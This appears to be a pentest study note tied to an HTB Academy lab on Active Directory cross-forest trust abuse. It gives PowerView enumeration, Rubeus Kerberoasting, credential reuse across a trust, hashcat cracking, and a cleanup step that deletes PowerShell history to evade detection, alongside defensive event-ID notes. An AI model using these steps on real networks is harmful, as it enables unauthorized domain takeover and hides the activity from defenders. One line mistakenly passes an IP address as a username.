# Cross-Forest Trust Abuse — Windows Active Directory Lateral Movement
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ AD_HUB]]

> [!TLDR]
> **WHEN:** You have compromised a domain within an Active Directory forest and discover bidirectional or inbound forest trusts, allowing you to expand your attack scope beyond the initial boundary.
>
> **FLOW:** DISCOVER TRUSTS → ENUMERATE FOREIGN PRINCIPALS/SPNs → EXECUTE CROSS-FOREST ATTACK (Kerberoasting/Auth) → CRACK/PIVOT → FOREST COMPROMISE
>
> **PRIMARY CHECKS:** `Get-DomainTrust` → `Get-DomainForeignGroupMember` → `Get-DomainUser -SPN -Domain <trusted_domain>`
>
> **GOAL:** Exploit trust authentication flows, administrative privilege overlap, and foreign group memberships to achieve lateral movement and complete compromise across multiple Active Directory forests.

---

## 🎯 OBJECTIVE

Leverage bidirectional forest trust relationships to expand the attack scope beyond the initially compromised domain. This manual details how to perform cross-forest Kerberoasting, identify administrative privilege overlap via foreign security principals, and understand SID History abuse scenarios to transform a single-domain foothold into comprehensive multi-forest control.

---

# 🔎 01 — DISCOVERY

## Automated

```powershell
# Import PowerView for cross-domain enumeration
Import-Module .\PowerView.ps1

# Enumerate accounts with SPNs in the trusted domain
Get-DomainUser -SPN -Domain FREIGHTLOGISTICS.LOCAL | Select-Object SamAccountName

# Enumerate foreign security principals in the trusted domain
Get-DomainForeignGroupMember -Domain FREIGHTLOGISTICS.LOCAL
```

## Manual

### Trust & Group Membership Analysis
```powershell
# Check group membership for privileged accounts in trusted domain
Get-DomainUser -Domain FREIGHTLOGISTICS.LOCAL -Identity mssqlsvc | Select-Object samaccountname,memberof

# Convert foreign SID to readable account name
Convert-SidToName S-1-5-21-3842939050-3880317879-2865463114-500
# Result: INLANEFREIGHT\administrator
```

> [!CHECK]  
> **Key Indicators of Cross-Forest Vulnerability:**
> - **Bidirectional Trusts:** Increase the attack surface across forest boundaries.
> - **Foreign Group Membership:** Accounts from Forest A explicitly added to privileged groups (e.g., `Administrators`, `Domain Admins`) in Forest B.
> - **Password Reuse:** Similar admin account naming patterns or shared password practices across forests due to centralized management.
> - **Disabled SID Filtering:** Trust configurations that allow external SIDs to be honored, enabling SID History abuse.

---

# 🧭 02 — DECISION TREE

```text
                     INITIAL DOMAIN COMPROMISED
                          │
                          ▼
                 Enumerate Domain Trusts 
                 (Get-DomainTrust)
                          │
                          ▼
                 Is there a Bidirectional/Inbound Trust?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Enumerate Foreign   Trust is One-Way/
              Group Members &     External. Requires 
              Cross-Forest SPNs   different vector.
                    │
        ┌───────────┼───────────┐
        ▼           ▼           ▼
  Foreign Group   Cross-Forest   SID History
  Auth Reuse      Kerberoasting  Abuse (if migration)
        │           │           │
        ▼           ▼           ▼
  Test PSSession  Request TGS   Leverage preserved
  across trust    across trust  original domain SIDs
        │           │           │
        └─────┬─────┴─────┬─────┘
              ▼           ▼
        Crack Hashes & Establish Foothold in Target Forest
              │
              ▼
        COMPLETE MULTI-FOREST COMPROMISE
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Cross-Forest Kerberoasting

> [!WHEN]  
> A bidirectional or inbound forest trust exists, and you have identified service accounts (SPNs) in the trusted domain that are members of privileged groups.

### CHECK
```powershell
# 1. Enumerate SPNs in the trusted domain
Get-DomainUser -SPN -Domain FREIGHTLOGISTICS.LOCAL | Select-Object SamAccountName
# Expected: mssqlsvc, krbtgt, etc.

# 2. Assess target privileges
Get-DomainUser -Domain FREIGHTLOGISTICS.LOCAL -Identity mssqlsvc | Select-Object samaccountname,memberof
# Confirm: mssqlsvc is a member of CN=Domain Admins
```

### EXPLOIT
```powershell
# Execute Kerberoasting attack across the forest trust using Rubeus
.\Rubeus.exe kerberoast /domain:FREIGHTLOGISTICS.LOCAL /user:mssqlsvc /nowrap

# Key output indicators:
# [*] Target Domain          : FREIGHTLOGISTICS.LOCAL
# [*] Total kerberoastable users : 1
# [*] Hash                   : $krb5tgs$23$*mssqlsvc$FREIGHTLOGISTICS.LOCAL$MSSQLsvc/sql01.freightlogistics.local:1433@FREIGHTLOGISTICS.LOCAL*$[hash_data]
```

---

## Attack Vector 2 — Foreign Group Membership & Password Reuse

> [!WHEN]  
> Enumeration reveals that an account from your compromised forest is a member of a privileged group (e.g., `Administrators`) in the trusted forest, often due to shared management or migration artifacts.

### CHECK
```powershell
# Enumerate foreign security principals in trusted domain
Get-DomainForeignGroupMember -Domain FREIGHTLOGISTICS.LOCAL

# Example Output:
# GroupDomain             : FREIGHTLOGISTICS.LOCAL
# GroupName               : Administrators
# MemberDomain            : FREIGHTLOGISTICS.LOCAL
# MemberName              : S-1-5-21-3842939050-3880317879-2865463114-500
```

### EXPLOIT
```powershell
# 1. Convert the foreign SID to a readable name
Convert-SidToName S-1-5-21-3842939050-3880317879-2865463114-500
# Result: INLANEFREIGHT\administrator

# 2. Test administrative access across the forest trust (using known/reused credentials)
Enter-PSSession -ComputerName ACADEMY-EA-DC03.FREIGHTLOGISTICS.LOCAL -Credential INLANEFREIGHT\administrator

# 3. Verify connection to target forest DC
[ACADEMY-EA-DC03.FREIGHTLOGISTICS.LOCAL]: PS> whoami
# Output: inlanefreight\administrator
[ACADEMY-EA-DC03.FREIGHTLOGISTICS.LOCAL]: PS> ipconfig /all
```

---

## Attack Vector 3 — SID History Abuse (Cross-Forest)

> [!WHEN]  
> A user account was migrated from Forest A to Forest B, and SID filtering is disabled on the trust, allowing the original domain SIDs to be preserved in the `SID History` attribute.

### CONCEPT & PREREQUISITES
- **User Migration:** Account moved from Forest A (INLANEFREIGHT.LOCAL) to Forest B (CORP.LOCAL).
- **SID Retention:** Original administrative SIDs preserved in the `SID History` attribute.
- **Trust Exploitation:** SID filtering is disabled, allowing the target forest to honor the external SIDs for unauthorized privilege escalation.
- **Attack Flow:** Authenticate to Forest B → Present token with Forest A Admin SID in SID History → Gain unauthorized cross-forest admin access.

---

# 🧪 04 — VERIFICATION (HTB Academy Lab Context)

### Lab Question
*"Perform a cross-forest Kerberoast attack and obtain the TGS for the `mssqlsvc` user. Crack the ticket and submit the account's cleartext password as your answer."*

### STEP-BY-STEP SOLUTION

#### 1. Initial Enumeration
```powershell
# RDP to Windows attack host: xfreerdp /v:10.129.44.185 /u:htb-student /p:'Academy_student_AD!'
# Open PowerShell as Administrator
cd C:\Tools\
Import-Module .\PowerView.ps1

# Enumerate SPNs in trusted domain
Get-DomainUser -SPN -Domain FREIGHTLOGISTICS.LOCAL | Select-Object SamAccountName
```

#### 2. Target Assessment
```powershell
# Verify target account privileges
Get-DomainUser -Domain FREIGHTLOGISTICS.LOCAL -Identity mssqlsvc | Select-Object samaccountname,memberof
```

#### 3. Cross-Forest Kerberoasting Execution
```powershell
# Execute Kerberoasting attack across forest trust
.\Rubeus.exe kerberoast /domain:FREIGHTLOGISTICS.LOCAL /user:mssqlsvc /nowrap

# Extract the TGS ticket hash from the output
```

#### 4. Hash Cracking (Linux Attack Host)
```bash
# Transfer hash to Kali/Linux system
echo '$krb5tgs$23$*mssqlsvc$FREIGHTLOGISTICS.LOCAL$MSSQLsvc/sql01.freightlogistics.local:1433@FREIGHTLOGISTICS.LOCAL*$[hash_data]' > mssqlsvc_hash.txt

# Crack with Hashcat (Mode 13100 for Kerberos 5 TGS-REP)
hashcat -m 13100 mssqlsvc_hash.txt /usr/share/wordlists/rockyou.txt

# Alternative: John the Ripper
john --format=krb5tgs mssqlsvc_hash.txt --wordlist=/usr/share/wordlists/rockyou.txt
```

> [!SUCCESS]  
> **Lab Answer:** `[Cleartext password obtained from hash cracking]`

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Cross-forest authentication generates distinct Event IDs on both the source and target Domain Controllers. Clean up local artifacts to maintain operational security.

### Cleanup Procedures
```powershell
# 1. Purge all Kerberos tickets from the current session
klist purge

# 2. Clear PowerShell command history
Remove-Item $env:APPDATA\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt -ErrorAction SilentlyContinue
Clear-History

# 3. Exit any active remote sessions
Exit-PSSession
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
CROSS-FOREST TRUST ABUSE WORKFLOW
│
├── 1. DISCOVER TRUSTS
│    └── Get-DomainTrust → Identify bidirectional/inbound relationships
│
├── 2. ENUMERATE CROSS-FOREST TARGETS
│    ├── Get-DomainForeignGroupMember (Find overlapping admin access)
│    └── Get-DomainUser -SPN -Domain <trusted_domain> (Find kerberoastable targets)
│
├── 3. EXECUTE ATTACK
│    ├── Vector A: Test PSSession with reused credentials (Foreign Group)
│    └── Vector B: .\Rubeus.exe kerberoast /domain:<trusted> /user:172.16.5.25
│
├── 4. CRACK & PIVOT
│    └── Hashcat (Mode 13100) → Gain cleartext → Access target forest
│
└── 5. CLEANUP
     └── klist purge → Clear history → Exit sessions
```

---

# ⚡ 07 — QUICK REFERENCE

| Goal | Command / Syntax |
|---|---|
| **Enum Cross-Forest SPNs** | `Get-DomainUser -SPN -Domain FREIGHTLOGISTICS.LOCAL` |
| **Enum Foreign Group Members** | `Get-DomainForeignGroupMember -Domain FREIGHTLOGISTICS.LOCAL` |
| **Convert Foreign SID** | `Convert-SidToName S-1-5-21-...-500` |
| **Cross-Forest Kerberoast** | `.\Rubeus.exe kerberoast /domain:FREIGHTLOGISTICS.LOCAL /user:mssqlsvc /nowrap` |
| **Test Cross-Forest Auth** | `Enter-PSSession -ComputerName <target_dc> -Credential inlanefreight.local\forend` |
| **Hashcat Kerberoast** | `hashcat -m 13100 hash.txt /usr/share/wordlists/rockyou.txt` |
| **John Kerberoast** | `john --format=krb5tgs hash.txt --wordlist=/usr/share/wordlists/rockyou.txt` |
| **Purge Tickets** | `klist purge` |

---

# 🛡️ 08 — DEFENSIVE NOTES

| Attack Vector | Detection Signature (Event IDs) | Mitigation |
|---|---|---|
| **Cross-Forest Kerberoasting** | Event ID 4769 (Kerberos TGS Request) originating from a different forest's domain. | Monitor for anomalous TGS requests across trust boundaries. Enforce AES encryption for all SPNs. |
| **Foreign Group Auth** | Event ID 4624 (Logon Type 3) showing a user from Forest A successfully authenticating to a high-value resource in Forest B. | Implement **Selective Authentication** on forest trusts to restrict which users can authenticate across the boundary. |
| **SID History Abuse** | Event ID 4769 showing SIDs from an external forest in the ticket's SID History field. | **Enable SID Filtering** on all external forest trusts (enabled by default for external trusts, but must be manually enforced for forest trusts if needed). |
| **Password Reuse** | Successful logons following a compromise in a trusted forest. | Enforce strict, isolated password policies per forest. Use Privileged Access Workstations (PAWs) and unique administrative credentials per forest. |

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **The vulnerability is not "the trust exists."**
> 
> The vulnerability is **the implicit trust and administrative overlap between forests, combined with weak password hygiene and disabled SID filtering, which allows attackers to pivot seamlessly from a low-security child/peer forest into a high-security root forest.**

> [!TLDR]  
> **1. Discover trusts → 2. Enumerate foreign groups & cross-forest SPNs → 3. Execute Kerberoasting or reuse foreign group credentials → 4. Crack hashes → 5. Pivot to target forest → 6. Purge tickets.**

> [!WARNING]  
> **Cross-forest attacks are highly visible.** Authenticating across a forest boundary generates distinct, correlatable logs on both sides of the trust. Always verify if **Selective Authentication** or **SID Filtering** is enabled before attempting SID History abuse or foreign group authentication, as these controls will silently block the attack and generate immediate security alerts.

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ AD_HUB]]  ·  Manual home → [[README]]

